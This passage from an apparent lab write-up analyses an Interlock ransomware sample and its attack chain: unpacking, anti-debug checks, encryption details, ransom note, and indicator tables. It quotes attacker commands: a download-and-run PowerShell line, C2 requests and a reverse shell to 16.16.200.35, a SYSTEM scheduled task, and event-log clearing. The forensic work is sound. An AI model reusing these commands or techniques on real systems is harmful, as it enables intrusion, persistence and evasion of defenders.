12159	00121b0e	0052430e	Section(4)['.rsrc']	0b	U	ProductName
12160	00121b28	00524328	Section(4)['.rsrc']	0a	U	chorussing
12161	00121b46	00524346	Section(4)['.rsrc']	0e	U	ProductVersion
12162	00121b64	00524364	Section(4)['.rsrc']	05	U	1.0.5
12163	00121b76	00524376	Section(4)['.rsrc']	0b	U	VarFileInfo
```

Q14- After unpacking the ransomware sample, what is the compilation timestamp of the unpacked payload?

Answer: `2025-02-21 14:50:09`

Reason: After launching the sample (`sample.exe`, PID `7040`/`7248`) in the isolated analysis VM, `pe-sieve64.exe` was run against the live process, detecting a fully replaced in-memory PE image (`ep_modified`, `nt_hdr_modified`, `sec_hdr_modified` all flagged true, module at `0xEE0000`), confirming the TLS-callback-driven unpacking had already executed. The dumped output (`process_7040\`, 320KB, matching the reported module size of `0x50000`) was then loaded into PEStudio, where the File Header section revealed the PE timestamp field: `stamp > compiler: 0x67B892A1 : Fri Feb 21 14:50:09 2025 (UTC)`, giving a compilation timestamp of `2025-02-21 14:50:09 UTC` for the unpacked ransomware payload.

```
Process: sample.exe (PID 7040/7248)
Tool: pe-sieve64.exe
Findings: ep_modified=true, nt_hdr_modified=true, sec_hdr_modified=true
Module Base: 0xEE0000
Dump Size: 0x50000 (320KB)
Analysis Tool: PEStudio
Compile Timestamp: 0x67B892A1 -> 2025-02-21 14:50:09 UTC
```

```json
// pe-sieve64 dump report for process 7040
 {
  "pid" : 7040,
  "output_dir" : "process_7040",
  "dumped" : 
  {
   "total" : 1,
   "dumped" : 1
  },
  "dumps" : [
   {
    "module" : "ee0000",
    "module_size" : "50000",
    "dump_file" : "ee0000.sample.exe",
    "dump_mode" : "REALIGNED",
    "is_shellcode" : 0,
    "status" : 1
   }
  ]
 }
```

![image.png](image%2019.png)

![image.png](image%2020.png)

# Persistence

Q15- Continuing to reverse the unpacked payload, what is the name of the scheduled task it creates to escalate privileges and re-execute as `SYSTEM`?

Answer: `TaskSystem`

Reason: Reversing the unpacked payload, loaded in IDA Pro at the `pe-sieve`-reported runtime base `0xEE0000`, choosing the load the binary manually section by section, declining the TLS entries load, revealed the persistence and privilege-escalation mechanism in the `.rdata` section as a plain string at `.rdata:00F130C4`: `schtasks /create /sc DAILY /tn "TaskSystem" /tr "cmd /C cd %s && %s" /st 20:00 /ru system > nul`. This confirms the ransomware creates a scheduled task named `TaskSystem`, registered to run daily at `20:00` under the SYSTEM account (`/ru system`), executing a format-string command (`cmd /C cd %s && %s`) that the payload populates at runtime with its own staging directory and executable, giving it a reliable mechanism to re-execute with SYSTEM-level privileges regardless of the originally compromised user's own privilege level.

```powershell
Location: .rdata:00F130C4
Command String: schtasks /create /sc DAILY /tn "TaskSystem" /tr "cmd /C cd %s && %s" /st 20:00 /ru system > nul
Task Name: TaskSystem
Schedule: DAILY, 20:00
Run As: SYSTEM
Command Template: cmd /C cd <staging_dir> && <payload>
MITRE ATT&CK: T1053.005
```

![image.png](image%2021.png)

Q16- What exception code is raised by the anti-debug check when a debugger is detected? (Format: 0xXXXXXXXX)

Answer: `0x406D1388`

Reason: After unpacking `sample.exe` via pe-sieve32 (confirmed PE32/I386 via DIE first) and loading the resulting `unpacked.exe` into Ghidra as a local decompiler fallback (IDA's Hex-Rays cloud decompiler was unavailable in the isolated, offline analysis VM), static cross-reference analysis in both IDA and Ghidra showed zero code references to `AddVectoredExceptionHandler`, `RaiseException`, or related exception APIs, confirming these are resolved dynamically at runtime rather than called directly. This matched `capa`'s static finding of `resolve function by parsing PE exports`, ruling out further static tracing as productive.

Dynamic analysis in `x32dbg` (32-bit build, matching the confirmed PE32 architecture) was used instead: a breakpoint set on `RtlAddVectoredExceptionHandler` (the `ntdll`-level function underlying `AddVectoredExceptionHandler`) caught the sample registering its own Vectored Exception Handler (VEH) at runtime. Reading the second stack argument (`[esp+8]`) at that breakpoint, the standard second parameter to `AddVectoredExceptionHandler`, revealed the registered handler's address as `00DF3C70`, a location inside the sample's own unpacked code. Navigating directly to that address in the disassembler exposed the handler's logic, including the comparison `cmp dword ptr ds:[edx], 406D1388`, checking the incoming exception record's code against `0x406D1388`. This is the well-documented `MS_VC_EXCEPTION` code, historically used by Visual C++'s `SetThreadName` mechanism to signal a debugger via `RaiseException`. Checking for this specific exception code is a known anti-debug technique: its presence or handling behavior is used to infer that a debugger is attached to the process. Detailed steps and screenshots are shown below.

More context for step #10 since this is the breakthrough: Hit `RtlAddVectoredExceptionHandler` breakpoint; read `[esp+8]` = `00DF3C70` (handler address). This value was identified by consulting the documented Win32 API signature, `AddVectoredExceptionHandler(ULONG First, PVECTORED_EXCEPTION_HANDLER Handler)`, which takes exactly two arguments. Since this is a `__stdcall` function with arguments pushed right-to-left, the stack layout at the breakpoint (function entry) placed the return address at `[esp+0]`, the `First` flag at `[esp+4]`, and the `Handler` function pointer, the value needed, at `[esp+8]`. Reading that slot yielded `00DF3C70`, an address inside the sample's own unpacked code, confirming this was the custom exception handler being registered rather than an unrelated argument.

| Step | Action | Screenshot/Output |
| --- | --- | --- |
| 1 | Confirmed PE32/I386 architecture via Detect It Easy (DIE) before selecting `pe-sieve32.exe` | (see below screenshots) |
| 2 | Ran `pe-sieve32.exe /pid <PID>` repeatedly to catch the post-TLS-unpacking window; result showed `Replaced: 1` | `C:\Users\Administrator\Desktop\Start Here\Tools\Malware Analysis>pe-sieve32.exe /pid 7408
PID: 7408
Output filter: no filter: dump everything (default)
Dump mode: autodetect (default)` |
| 3 | Loaded `unpacked.exe` in IDA (Manual load, base `0xDF0000`, TLS entries declined) as first static attempt |  |
| 4 | Switched to Ghidra `CodeBrowser` (local decompiler); imported `unpacked.exe` at base `0xDF0000` | (see below screenshots) |
| 5 | Confirmed zero code cross-references to `AddVectoredExceptionHandler` in both IDA and Ghidra | (see below screenshots) |
| 6 | `capa` static scan flagged dynamic export resolution but no direct anti-debug rule match | `PS C:\Users\Administrator\Desktop\Start Here\Tools\Memory Analysis> capa "C:\Users\Administrator\Desktop\Start Here\unpacked.exe”`
Capa output shown below |
| 7 | Ran `sample.exe` in x32dbg (32-bit build confirmed via title bar), set `bp RaiseException` and `bp AddVectoredExceptionHandler` | (see below screenshots) |
| 8 | Stepped through 3 TLS callback breakpoints (unpacking), then hit entry point breakpoint | (see below screenshots) |
| 9 | First-chance exception `0x80000003` (`EXCEPTION_BREAKPOINT`) encountered, ruled out as incidental after passing it through | (see below screenshots) |
| 10 | Hit `RtlAddVectoredExceptionHandler` breakpoint; read `[esp+8]` = `00DF3C70` (handler address) | (see below screenshots) |
| 11 | Navigated to `00DF3C70`; found `cmp dword ptr ds:[edx], 406D1388` | (see below screenshots) |

![image.png](image%2022.png)

![image.png](image%2023.png)

![image.png](image%2024.png)

```powershell
PS C:\Users\Administrator\Desktop\Start Here\Tools\Memory Analysis> capa "C:\Users\Administrator\Desktop\Start Here\unpacked.exe"
┍━━━━━━━━━━━━━━━━━━━━━━━━┯━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┑
│ md5                    │ cba894338856116bea80d74341264c05                                                   │
│ sha1                   │ cff48df3ad4553629476c16a912d9bf4daa58c0c                                           │
│ sha256                 │ d262b46cb33be2e181cabca0742a6d7e4f602b2f80f5de453b6e42679e077572                   │
│ analysis               │ static                                                                             │
│ os                     │ windows                                                                            │
│ format                 │ pe                                                                                 │
│ arch                   │ i386                                                                               │
│ path                   │ C:/Users/Administrator/Desktop/Start Here/unpacked.exe                             │
┕━━━━━━━━━━━━━━━━━━━━━━━━┷━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┙

┍━━━━━━━━━━━━━━━━━━━━━━━━┯━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┑
│ ATT&CK Tactic          │ ATT&CK Technique                                                                   │
┝━━━━━━━━━━━━━━━━━━━━━━━━┿━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┥
│ DEFENSE EVASION        │ Obfuscated Files or Information T1027                                              │
│                        │ Obfuscated Files or Information::Indicator Removal from Tools T1027.005            │
├────────────────────────┼────────────────────────────────────────────────────────────────────────────────────┤
│ EXECUTION              │ Shared Modules T1129                                                               │
┕━━━━━━━━━━━━━━━━━━━━━━━━┷━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┙

┍━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┯━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┑
│ MBC Objective               │ MBC Behavior                                                                  │
┝━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┿━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┥
│ ANTI-STATIC ANALYSIS        │ Executable Code Obfuscation::Argument Obfuscation [B0032.020]                 │
│                             │ Executable Code Obfuscation::Stack Strings [B0032.017]                        │
├─────────────────────────────┼───────────────────────────────────────────────────────────────────────────────┤
│ DATA                        │ Encode Data::XOR [C0026.002]                                                  │
├─────────────────────────────┼───────────────────────────────────────────────────────────────────────────────┤
│ DEFENSE EVASION             │ Obfuscated Files or Information::Encoding-Standard Algorithm [E1027.m02]      │
├─────────────────────────────┼───────────────────────────────────────────────────────────────────────────────┤
│ EXECUTION                   │ Install Additional Program [B0023]                                            │
┕━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┷━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┙

┍━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┯━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┑
│ Capability                                           │ Namespace                                            │
┝━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┿━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┥
│ contain obfuscated stackstrings (3 matches)          │ anti-analysis/obfuscation/string/stackstring         │
│ encode data using XOR (22 matches)                   │ data-manipulation/encoding/xor                       │
│ encrypt data using Salsa20 or ChaCha                 │ data-manipulation/encryption/salsa20                 │
│ contain a thread local storage (.tls) section        │ executable/pe/section/tls                            │
│ contain an embedded PE file                          │ executable/subfile/pe                                │
│ parse PE header (3 matches)                          │ load-code/pe                                         │
│ resolve function by parsing PE exports (2 matches)   │ load-code/pe                                         │
┕━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┷━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┙
```

![image.png](image%2025.png)

![image.png](image%2026.png)

![image.png](image%2027.png)

![image.png](image%2028.png)

![image.png](image%2029.png)

![image.png](image%2030.png)

![image.png](image%2031.png)

Q17- What file extension does the ransomware use for the temporary helper DLL dropped during self-deletion?

Answer: `.wasd`

Reason: Static string analysis of the unpacked binary in IDA (`.rdata` section) recovered the format string `%s/tmp%d.wasd`, a `printf`-style template that generates the helper DLL's filename by combining a directory path with a numeric identifier, appending `.wasd` as the extension. This string sits adjacent to a cluster of self-deletion and cleanup related CLI-style flags (`--directory`, `--file`, `--delete`, `--system`, `--release-files`), confirming it's part of the ransomware's self-removal routine, which drops a short-lived helper DLL, used to delete the main binary after execution since a running process cannot delete its own locked file, named with this disguised, non-standard `.wasd` extension to avoid looking like an obvious DLL to casual inspection.

```powershell
# From IDA Strings

.rdata:00E2304D	0000000C	C	--directory
.rdata:00E23059	00000007	C	--file
.rdata:00E23065	00000009	C	--delete
.rdata:00E2306E	00000009	C	--system
.rdata:00E23077	00000010	C	--release-files
.rdata:00E23088	00000009	C	chc_hash
.rdata:00E2309C	0000000E	C	%s/tmp%d.wasd
```

Q18- How many Windows Event Log channels does the ransomware clear during post-encryption cleanup?

Answer: 5

Reason: Static string analysis of the unpacked binary's `.rdata` section revealed a UTF-16LE encoded list of Windows Event Log channel names sitting together: `Application`, `Security`, `Setup`, `System`, and `Forwarded Events`. These are the five standard/default Windows Event Log channels, and their presence as a contiguous block of channel-name strings, rather than command-line arguments or config values, strongly indicates they're the argument list the ransomware iterates over when calling `EvtClearLog` (via `wevtapi.dll`, confirmed earlier as a dynamically-resolved import with no static call cross-reference) during its post-encryption cleanup routine, distinct from the separate `wevtutil.exe cl` PowerShell-driven cleanup observed earlier at `08:22:19`/`08:23:57 UTC`, which only targeted 3 channels (`Application`, `System`, `Security`).

![image.png](image%2032.png)

# Impact

Q19- What is the name of the open-source cryptographic library statically linked in the unpacked ransomware binary?

Answer: `LibTomCrypt`

Reason: Static string analysis of the unpacked binary's `.rdata` section recovered numerous embedded compiler-generated assert and debug strings containing full relative source file paths (`src/misc/crypt/crypt_find_cipher.c`, `src/misc/crypt/crypt_register_cipher.c`, `src/modes/cbc/cbc_decrypt.c`, among others), each paired with a NULL-check assertion message (`name != NULL`, `cipher != NULL`, `hash != NULL`, `prng != NULL`). This directory and file naming convention, along with the specific function-family naming (`crypt_register_*`, `crypt_find_*`, CBC mode implementation under `src/modes/`), is unique to `LibTomCrypt`'s actual source tree structure, confirming the ransomware statically links this library, likely compiled with debug assertions left enabled, which is what leaked these paths into the binary rather than being stripped.

![image.png](image%2033.png)

Q20- What is the name of the hash algorithm registered during the ransomware's crypto subsystem initialization?

Answer: `chc_hash`

Reason: Static string analysis of `.rdata` recovered the source path `src/hashes/chc/chc.c` alongside the registered algorithm name `chc_hash`, plus supporting assert strings (`md != NULL`, `in != NULL`, `out != NULL`) and the adjacent cipher identifiers `aes`/`rijndael` and label `CHC`. This confirms the ransomware initializes its crypto subsystem (`LibTomCrypt`) by registering `chc_hash`, `LibTomCrypt`'s CHC (Cipher Hash Construction) hash, which derives a hash function from a block cipher rather than using a purpose-built hash algorithm like SHA-256. The nearby `aes`/`rijndael` strings indicate AES is the underlying block cipher driving this CHC-constructed hash.

![image.png](image%2034.png)

Q21- What is the size (in bytes) of the DER-encoded RSA public key embedded in the ransomware binary for encrypting per-file AES keys?

Answer: `550`

Reason: Since the ransomware follows the standard hybrid-encryption pattern, per-file AES keys wrapped by a hardcoded RSA public key so only the attacker holding the matching private key can recover them, the embedded public key had to exist somewhere in the binary as a standard DER-encoded `SubjectPublicKeyInfo` (SPKI) structure. Static string analysis had already surfaced `src/pk/rsa/rsa_import.c` and `src/pk/asn1/x509/x509_decode_subject_public_key_info.c` as the `LibTomCrypt` source files responsible for parsing this structure, but neither IDA nor Ghidra resolved any code cross-references to those assert strings, so the parsing call site itself was untraceable. Pivoting to a raw byte-pattern search in `.rdata` for `30 82`, the ASN.1 tag for a constructed SEQUENCE combined with a 2-byte long-form length indicator, located a match at `00E21640`. Reading the following two length bytes (`02 22`) as a big-endian value gives `546`, and adding the 4-byte tag/length header yields a total DER structure size of `550` bytes, matching the standard, recognizable size for a DER-encoded 4096-bit RSA public key.

![image.png](image%2035.png)

```powershell
# Ghidra DER RSA public key length breakdown
30 = the tag — "this is a SEQUENCE" (a container/structure marker)
- 82 = a flag/indicator — "the length won't fit in one byte, so read the next 2 bytes as the length"
- 02 22 = the actual length value (546) — this only exists as 2 bytes because 82 told you to expect 2

The 02 22 value (546) tells you how many bytes of content come after the header — it does NOT include the header bytes themselves. The header (30 82 02 22) is 4 separate bytes sitting on disk before that content starts. So to get the total size of the whole structure as it exists in the file (header + content together), you literally count: 4 header bytes + 546 content bytes = 550 bytes total.

┌──(kali㉿kali)-[~/ctf_stuff/defsec]
└─$ xxd rsa4096_pub.der # example 4096-bit RSA DER key
00000000: 3082 0222 300d 0609 2a86 4886 f70d 0101  0.."0...*.H.....
00000010: 0105 0003 8202 0f00 3082 020a 0282 0201  ........0.......
```

Q22- What is the name of the Windows API function resolved as a fallback when `rand_s` is unavailable for secure random number generation?

Answer: `SystemFunction036`

Reason: Static string analysis of `.rdata` revealed a cluster of strings consistent with runtime API resolution via `GetProcAddress`/`LoadLibrary`: `msvcrt.dll` paired with `rand_s`, followed immediately by `advapi32.dll` paired with `SystemFunction036`. This layout matches the well-documented Windows C Runtime (CRT) behavior where `rand_s()` internally calls `RtlGenRandom` for cryptographically secure randomness, but `RtlGenRandom` is exported from `advapi32.dll` under its undocumented internal name `SystemFunction036` rather than its friendly name. The binary's DLL and function name pairing here indicates it first attempts to resolve `rand_s` from `msvcrt.dll`, and falls back to manually resolving `SystemFunction036` from `advapi32.dll` if that fails, ensuring it always has access to secure randomness, likely for generating the per-file AES keys or initialization vectors (IVs), even in stripped-down or non-standard CRT environments.

```nasm
        00e2ae60 6d 00 73        unicode    u"msvcrt.dll"
                 00 76 00 
                 63 00 72 
        00e2ae76 72 61 6e        ds         "rand_s"
                 64 5f 73 00
        00e2ae7d 00              ??         00h
        00e2ae7e 61 00 64        unicode    u"advapi32.dll"
                 00 76 00 
                 61 00 70 
        00e2ae98 53 79 73        ds         "SystemFunction036"
                 74 65 6d 
                 46 75 6e 
        00e2aeac 6d 00 73        unicode    u"msvcrt.dll"
                 00 76 00 
                 63 00 72 
        00e2aec2 5f 5f 5f        ds         "___lc_codepage_func"
                 6c 63 5f 
                 63 6f 64 
```

Q23- What file extension does the ransomware append to files after encrypting them?

Answer: `.!NT3RLOCK`

Reason: The static string list from `.data` (`00E21600`) directly contains the literal `.!NT3RLOCK` extension string, and this was independently confirmed by live behavioral observation during detonation, where encrypted files on the analysis VM, for example `Wallpaper_light.png.!NT3RLOCK`, and later the analyst's own IDA license and signature files, were visibly renamed with this appended extension, matching Interlock Group's documented branding.

```
Static Evidence: .data:00E21600 -> ".!NT3RLOCK"
Dynamic Evidence: Files renamed with ".!NT3RLOCK" appended during detonation (e.g. Wallpaper_light.png.!NT3RLOCK)
Attribution: Matches Interlock Group ransomware branding
```

Q24- How many directory names are in the ransomware's hardcoded exclusion list that it skips during recursive encryption?

Answer: 14

Reason: Initial extraction of the exclusion list from `.data` via IDA/Ghidra's automated string detection surfaced only 13 directory names (`$Recycle.Bin`, `Documents and Settings`, `PerfLogs`, `ProgramData`, `Recovery`, `System Volume Information`, `Windows`, `$RECYCLE.BIN`, `AppData`, `WindowsApps`, `Windows Defender`, `WindowsPowerShell`, `Windows Defender Advanced Threat Protection`), but a noticeable unexplained gap between several string addresses, an 87-byte gap between `$Recycle.Bin` at `00E21020` and `Documents and Settings` at `00E21084`, indicated the automated extractor had missed something. Manually inspecting the raw disassembly bytes within that gap revealed a 14th directory name, `Boot`, at `00E21052`, padded with null bytes on either side and consequently invisible to the standard string-detection heuristics. This confirms the exclusion list actually contains 14 hardcoded directory names, not the 13 the tooling initially surfaced.

You can also change the minimum string length to 4, giving all possible directories.

```nasm
data:00E2104D                 db    0
.data:00E2104E                 db    0
.data:00E2104F                 db    0
.data:00E21050                 db    0
.data:00E21051                 db    0
.data:00E21052                 db  42h ; B
.data:00E21053                 db  6Fh ; o
.data:00E21054                 db  6Fh ; o
.data:00E21055                 db  74h ; t
.data:00E21056                 db    0
.data:00E21057                 db    0
.data:00E21058                 db    0
.data:00E21059                 db    0
.data:00E2105A                 db    0
```

![image.png](image%2036.png)

![image.png](image%2037.png)

Q25- What DLL does the ransomware use to terminate processes that hold locks on target files before encryption?

Answer: `RstrtMgr.DLL`

Reason: During dynamic analysis in `x32dbg`, the same detonation session used for the anti-debug exception-code investigation, `RstrtMgr.DLL` was observed loading into the sample's process at runtime. This is the Windows Restart Manager API, a legitimate mechanism originally designed for graceful application updates and reboots, that lets a caller enumerate which processes currently hold open handles or locks on a given file. The ransomware abuses this same API to identify and forcibly terminate any process locking a target file, for example an application with the file open, immediately before encrypting it, ensuring the encryption routine doesn't fail or skip files due to sharing violations.

![image.png](image%2038.png)

# Command and Control

Q26- What is the full Tor hidden service domain (excluding http:// and the path) used for ransom negotiation?

Answer: `ebhmkoohccl45qesdbvrjqtyro2hmhkmh6vkyfyjjzfllm3ix72aqaid.onion`

Reason: *(see below)*

Q27- What is the unique Organization ID embedded in the ransom note that identifies this specific victim?

Answer: `39J3LPOYPTPOK1HCQ4CVEH395SORZKL8LOV5G4KB3UEKFDG6M8ID3970QLUR`

Reason: Both values were recovered directly from `FIRST_READ_ME.txt`, the ransom note dropped on the analysis VM's desktop during live detonation. The note instructs the victim to reach negotiators via a Tor hidden service (`ebhmkoohccl45qesdbvrjqtyro2hmhkmh6vkyfyjjzfllm3ix72aqaid.onion/chat.php`, with a clearnet Tor2web-style `.onion.ly` mirror also provided as a fallback for victims without Tor Browser), and to identify themselves in that negotiation chat using a unique per-victim Organization ID. This scoping mechanism lets the Interlock operators track and correlate ransom payments and communications to the specific compromised organization without needing any other identifying information exchanged. The note also follows the now-standard double-extortion template, threatening data leak and publication within 72 hours and citing regulatory frameworks (GDPR, HIPAA, CCPA, GLBA, NYDFS) to pressure payment.

![image.png](image%2039.png)

# Attack Chain

| Time (UTC) | Stage | Detail | MITRE |
| --- | --- | --- | --- |
| 2026-05-04 07:56:18.721 | Initial Access | ClickFix lure — Chrome visits hxxp://`16.16.200.35`/ titled "FortiClient VPN - Verification Required" | T1204 |
| 2026-05-04 07:56:43.261 | Initial Access | Hidden PowerShell executes clipboard-pasted command: `iwr MintLoader.js -o update.js; wscript update.js` | T1204.004 |
| 2026-05-04 07:56:53.845 | Command and Control | Obfuscated PowerShell (curl-alias trick, via `conhost --headless`) decodes and requests `http://16.16.200.35/1.php?s=449e2bae-...` | T1027, T1071.001 |
| 2026-05-04 07:56:58.029 | Persistence | Registry Run key `NodeRuntimeCheck` set, pointing to `node.exe` + `k4myle3i.dll` (InterlockRAT payload) | T1547.001 |
| 2026-05-04 ~07:57 | Command and Control | `node.exe` loads `k4myle3i.dll` → spawns `cmd.exe` → `cmd.exe` → `powershell.exe` reverse shell to `16.16.200.35`:4443 | T1071, T1059.001 |
| 2026-05-04 ~08:00 (est.) | Credential Access | Staged credential-harvesting tools in `C:\ProgramData\Microsoft\DeviceSync`, driven via nested `cmd.exe`/PowerShell chain from the RAT | T1552, T1003 |
| 2026-05-04 08:05:36.679 | Defense Evasion | `sc.exe create WinDevSync` loads BYOVD driver `winhvr.sys` (renamed `GameDriverX64.sys`), exploiting CVE-2025-61155 to kill EDR/AV via unauthenticated IOCTL, bypassing PPL | T1543.003, T1068 |
| 2026-05-04 ~08:1x (exfil script execution) | Exfiltration | PowerShell stage (shared `cS` deobfuscation function) exfiltrates data to Azure Blob Storage account `intaborsstorage` via SAS token | T1567.002 |
| 2026-05-04 08:22:19 / 08:23:57 | Defense Evasion | Attacker-driven cleanup script (`http://16.16.200.35/scripts/cleanup`) runs `wevtutil.exe cl` against Application/System/Security logs | T1070.001 |
| (Recycle Bin recovery timestamp) | Execution | Ransomware binary (`$RJOJ0OM.exe`, SHA256 `4A97599F...87A3EA9`) recovered from Recycle Bin under jmartin's SID | T1204.002 |
| (static analysis only) | Execution | Custom TLS-callback packer unpacks payload pre-entry-point; unpacked payload compiled 2025-02-21 14:50:09 UTC | T1027.002 |
| (static analysis only) | Privilege Escalation | Scheduled task `TaskSystem` created (`schtasks ... /st 20:00 /ru system`) to re-execute as SYSTEM daily | T1053.005 |
| (static analysis only) | Defense Evasion | VEH-based anti-debug check via `RaiseException(0x406D1388)` (MS_VC_EXCEPTION/SetThreadName abuse) | T1622 |
| (static analysis only) | Defense Evasion | Self-deletion via temp helper DLL (`%s/tmp%d.wasd`) | T1070.004 |
| (static analysis only) | Defense Evasion | Ransomware's own post-encryption cleanup clears 5 Event Log channels (Application, Security, Setup, System, Forwarded Events) via `EvtClearLog` | T1070.001 |
| (static analysis only) | Impact | Restart Manager (`RstrtMgr.DLL`) used to kill processes locking target files before encryption | T1489 |
| (static analysis only) | Impact | Files encrypted (AES + RSA-4096 key wrapping via LibTomCrypt, `chc_hash`/CHC), skipping 14 hardcoded excluded directories (incl. hidden `Boot`), appending `.!NT3RLOCK` extension | T1486 |
| (static analysis only) | Impact | Ransom note `FIRST_READ_ME.txt` dropped — double-extortion, 72hr deadline, Tor negotiation at `ebhmkoohccl45qesdbvrjqtyro2hmhkmh6vkyfyjjzfllm3ix72aqaid.onion/chat.php`, Org ID `39J3LPOYPTPOK1HCQ4CVEH395SORZKL8LOV5G4KB3UEKFDG6M8ID3970QLUR` | T1657 |

## Text Tree

```nasm
└── [Initial Access] Chrome visits hxxp://16[.]16[.]200[.]35/ "FortiClient VPN - Verification Required" (07:56:18.721 UTC)
     │    ClickFix lure — malicious command copied to clipboard, not downloaded
     │
     └── [T1204.004] Hidden PowerShell (07:56:43.261 UTC)
          │    iwr MintLoader.js -o update.js; wscript update.js
          │
          └── wscript.exe executes update.js
               │
               └── [T1027] Obfuscated PowerShell via conhost --headless (07:56:53.845 UTC) ← curl-alias trick
                    │    GET hxxp://16[.]16[.]200[.]35/1.php?s=449e2bae-3b8a-4eb8-a9b6-ac087f1bb665
                    │
                    ├── [T1547.001] Registry Run key "NodeRuntimeCheck" set (07:56:58.029 UTC)
                    │        → node.exe + k4myle3i.dll (InterlockRAT payload)
                    │
                    └── [C2] node.exe runs k4myle3i.dll (PID 12976)
                         │
                         └── cmd.exe (PID 7252)
                              │
                              └── cmd.exe (PID 12608)
                                   │
                                   └── powershell.exe (PID 8680)
                                        │
                                        └── [EID3] Net conn 10.10.11.145:65271 → 16[.]16[.]200[.]35:4443 ← reverse shell
                                        │
                                        ├── [T1552/T1003] Credential staging dir: C:\ProgramData\Microsoft\DeviceSync
                                        │
                                        ├── [T1543.003/T1068] sc.exe create WinDevSync (08:05:36.679 UTC)
                                        │        → loads winhvr.sys (renamed GameDriverX64.sys)
                                        │        → CVE-2025-61155 unauthenticated IOCTL, kills EDR/AV, bypasses PPL
                                        │
                                        ├── [T1567.002] PowerShell exfil stage (shared "cS" deobfuscation fn)
                                        │        → Azure Blob Storage account "intaborsstorage" via SAS token
                                        │
                                        └── [T1070.001] Cleanup script hxxp://16[.]16[.]200[.]35/scripts/cleanup (08:22:19 / 08:23:57 UTC)
                                                 → wevtutil.exe cl Application/System/Security

└── [Execution] Ransomware binary recovered from Recycle Bin as $RJOJ0OM.exe ← SHA256 4A97599F...87A3EA9
     │
     ├── [T1027.002] Custom TLS-callback packer unpacks payload pre-entry-point
     │        → unpacked payload compile timestamp 2025-02-21 14:50:09 UTC
     │
     ├── [T1053.005] schtasks /create /tn "TaskSystem" /st 20:00 /ru system ← privesc to SYSTEM
     │
     ├── [T1622] VEH anti-debug: RaiseException(0x406D1388) ← MS_VC_EXCEPTION/SetThreadName abuse
     │
     ├── [T1070.004] Self-deletion via temp helper DLL (%s/tmp%d.wasd)
     │
     ├── [T1070.001] EvtClearLog clears 5 channels: Application, Security, Setup, System, Forwarded Events
     │
     ├── [T1489] RstrtMgr.DLL terminates processes locking target files
     │
     └── [T1486] Encryption: AES + RSA-4096 key wrap (LibTomCrypt, chc_hash/CHC)
              │    skips 14 hardcoded excluded dirs (incl. hidden "Boot")
              │    appends .!NT3RLOCK extension
              │
              └── [T1657] Ransom note dropped: FIRST_READ_ME.txt
                       → Tor: ebhmkoohccl45qesdbvrjqtyro2hmhkmh6vkyfyjjzfllm3ix72aqaid[.]onion/chat.php
                       → Org ID: 39J3LPOYPTPOK1HCQ4CVEH395SORZKL8LOV5G4KB3UEKFDG6M8ID3970QLUR
```

# Artifacts

**Network**

| Type | Value |
| --- | --- |
| C2 IP | `16.16.200.35` |
| C2 URL (loader delivery) | `hxxp://16[.]16[.]200[.]35/1.php?s=449e2bae-3b8a-4eb8-a9b6-ac087f1bb665` |
| Cleanup script URL | `hxxp://16[.]16[.]200[.]35/scripts/cleanup` |
| Reverse shell port | `4443` |
| Victim internal IP | `10.10.11.145` |
| Exfil destination | `https://intaborsstorage.blob.core.windows.net/data?<SAS>` (Azure Blob Storage) |
| Tor negotiation domain | `ebhmkoohccl45qesdbvrjqtyro2hmhkmh6vkyfyjjzfllm3ix72aqaid[.]onion/chat.php` |
| Tor2web mirror | `ebhmkoohccl45qesdbvrjqtyro2hmhkmh6vkyfyjjzfllm3ix72aqaid[.]onion.ly` |

**Files**

| Type | Value |
| --- | --- |
| Initial dropper | `update.js` (`MintLoader.js`) |
| RAT payload | `k4myle3i.dll` |
| BYOVD driver (staged name) | `winhvr.sys` |
| BYOVD driver (original name) | `GameDriverX64.sys` |
| BYOVD driver SHA1 | `7556AE58C215B8245A43F764F0676C7A8F0FDD1A` |
| BYOVD signer | Fedeen Games Limited |
| Ransomware binary (Recycle Bin) | `$RJOJ0OM.exe` |
| Ransomware SHA256 | `4A97599FF5823166112D9221D0E824AF7896F6CA40CD3948EC129533787A3EA9` |
| Self-deletion helper DLL ext | `.wasd` |
| Encrypted file extension | `.!NT3RLOCK` |
| Ransom note | `FIRST_READ_ME.txt` |
| Credential staging directory | `C:\ProgramData\Microsoft\DeviceSync` |

**Persistence**

| Type | Value |
| --- | --- |
| Registry Run key | `NodeRuntimeCheck` |
| Scheduled task | `TaskSystem` (`schtasks /create /sc DAILY /tn "TaskSystem" /st 20:00 /ru system`) |
| Service (BYOVD load) | `WinDevSync` |

Malware Internals

| Type | Value |
| --- | --- |
